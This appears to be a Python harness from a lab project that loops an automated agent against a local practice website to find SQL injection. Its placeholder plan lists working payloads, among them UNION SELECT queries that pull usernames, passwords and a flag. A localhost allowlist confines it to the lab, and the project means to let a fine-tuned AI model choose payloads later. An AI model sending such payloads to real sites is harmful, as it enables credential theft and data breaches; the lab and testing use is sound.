"""
agent_loop.py
-------------
This is the HARNESS: the program that runs the agent in a loop. It:
  1. asks the "brain" what to try next,
  2. sends that to the website,
  3. reads the response and checks it for signs of SQL injection,
  4. decides whether to stop (found it / too many tries / out of time),
  5. writes a short report.

Right now the "brain" is a simple fixed list (a PLACEHOLDER). Later we will
replace the `brain_choose_next` function with our fine-tuned AI model, and the
rest of this file will keep working unchanged.

How to run it (the practice website must be running first):
    ./.venv/Scripts/python.exe targets/vuln_app/app.py      (in one terminal)
    ./.venv/Scripts/python.exe agent/agent_loop.py          (in another)
"""

import os
import sys
import time
import datetime
from urllib.parse import urlparse

# Make sure Python can find our other files (config.py, analyzer.py) in this folder.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import config
import analyzer

import requests  # a simple library for sending web requests


# ---------------------------------------------------------------------------
# SAFETY: refuse any target that is not on our localhost allowlist.
# ---------------------------------------------------------------------------
def safety_check(url):
    host = urlparse(url).hostname
    if host not in config.ALLOWED_HOSTS:
        raise SystemExit(
            f"REFUSED: '{host}' is not an allowed target. "
            f"Allowed: {sorted(config.ALLOWED_HOSTS)}"
        )


# ---------------------------------------------------------------------------
# THE PLACEHOLDER "BRAIN".
# Each entry is (thought, payload): a short reason, then the text to inject.
# This mimics the Thought -> Command style our AI will use. LATER, the AI
# decides these itself; for now we use a fixed plan so we can test the harness.
# ---------------------------------------------------------------------------
PLAN = [
    ("First do a normal search, to see how the page behaves normally.",
     "Laptop"),
    ("Add a single quote to see if it breaks the SQL query (error-based test).",
     "'"),
    ("Try an always-true condition to see if I can change the query's logic.",
     "' OR '1'='1"),
    ("Use a UNION to pull the hidden users table through the search box.",
     "' UNION SELECT id, username, password, role FROM users -- "),
    ("Use a UNION to steal the secret flag from the flags table.",
     "' UNION SELECT id, flag, flag, id FROM flags -- "),
]


def brain_choose_next(step_number, history):
    """Decide the next (thought, payload). Returns None when out of ideas.

    *** This function is the placeholder for the AI model. ***
    """
    if step_number < len(PLAN):
        return PLAN[step_number]
    return None


# ---------------------------------------------------------------------------
# THE ACTION: send the chosen payload to the website and return its response.
# ---------------------------------------------------------------------------
def run_action(payload):
    url = config.TARGET_URL + config.SEARCH_PATH
    response = requests.get(url, params={config.SEARCH_PARAM: payload}, timeout=10)
    return response.text


# ---------------------------------------------------------------------------
# THE MAIN LOOP.
# ---------------------------------------------------------------------------
def main():
    safety_check(config.TARGET_URL)
    print(f"Target: {config.TARGET_URL}  (localhost only)")
    print(f"Limits: at most {config.MAX_STEPS} steps or {config.TIME_LIMIT_SECONDS}s\n")

    history = []          # everything we tried and what happened
    evidence = []         # the proof lines for the report
    start_time = time.time()
    confirmed = False

    for step in range(config.MAX_STEPS):
        # Stop condition: out of time.
        if time.time() - start_time > config.TIME_LIMIT_SECONDS:
            print("Stopping: time limit reached.")
            break

        # Ask the brain what to try next.
        choice = brain_choose_next(step, history)
        if choice is None:
            print("Stopping: the brain has nothing left to try.")
            break
        thought, payload = choice

        # Stop condition: avoid repeating the exact same payload.
        already_tried = [h["payload"] for h in history]
        if payload in already_tried:
            print(f"Skipping a repeat payload: {payload!r}")
            continue

        print(f"--- Step {step + 1} ---")
        print(f"Thought: {thought}")
        print(f"Trying : {payload!r}")

        response_text = run_action(payload)

        # Analyze the response for signs of injection.
        error_sign = analyzer.looks_like_sql_error(response_text)
        flag = analyzer.contains_flag(response_text)
        history.append({"payload": payload, "error": error_sign, "flag": flag})

        if error_sign:
            print(f"  -> Database error leaked ('{error_sign}') = the site is INJECTABLE.")
            evidence.append(
                f"- Payload `{payload}` made the database show an error "
                f"(`{error_sign}`). This confirms SQL injection."
            )
            confirmed = True
        if flag:
            print(f"  -> Extracted secret data: {flag}")
            evidence.append(
                f"- Payload `{payload}` extracted secret data through the search box: `{flag}`."
            )
            confirmed = True
        if not error_sign and not flag:
            print("  -> no obvious sign of injection.")
        print()

        # Stop condition (success): we stole the secret flag, goal reached.
        if flag:
            print("Goal reached: injection confirmed AND secret data extracted.\n")
            break

    write_report(confirmed, evidence, history, start_time)


def write_report(confirmed, evidence, history, start_time):
    duration = round(time.time() - start_time, 1)
    now = datetime.date.today().isoformat()

    lines = []
    lines.append("# SQL Injection Assessment Report")
    lines.append("")
    lines.append(f"- **Target:** {config.TARGET_URL}{config.SEARCH_PATH} "
                 f"(parameter `{config.SEARCH_PARAM}`)")
    lines.append(f"- **Date:** {now}")
    lines.append(f"- **Steps taken:** {len(history)}")
    lines.append(f"- **Time taken:** {duration} seconds")
    verdict = "VULNERABLE to SQL injection" if confirmed else "No SQL injection confirmed"
    lines.append(f"- **Result:** {verdict}")
    lines.append("")
    if evidence:
        lines.append("## Evidence")
        lines.extend(evidence)
    else:
        lines.append("## Evidence")
        lines.append("- None found within the step/time limit.")
    lines.append("")
    lines.append("## Every step the agent took")
    lines.append("")
    lines.append("| # | payload sent | database error? | secret stolen? |")
    lines.append("|---|---|---|---|")
    for i, h in enumerate(history, start=1):
        err = h["error"] if h["error"] else "-"
        flag = h["flag"] if h["flag"] else "-"
        payload = h["payload"].replace("|", "\\|")
        lines.append(f"| {i} | `{payload}` | {err} | {flag} |")
    lines.append("")
    lines.append("_Note: the 'brain' that chose these payloads is a placeholder. "
                 "It will be replaced by the fine-tuned AI model later._")

    os.makedirs(os.path.dirname(config.REPORT_PATH), exist_ok=True)
    with open(config.REPORT_PATH, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")
    print(f"Report written to: {config.REPORT_PATH}")


if __name__ == "__main__":
    main()
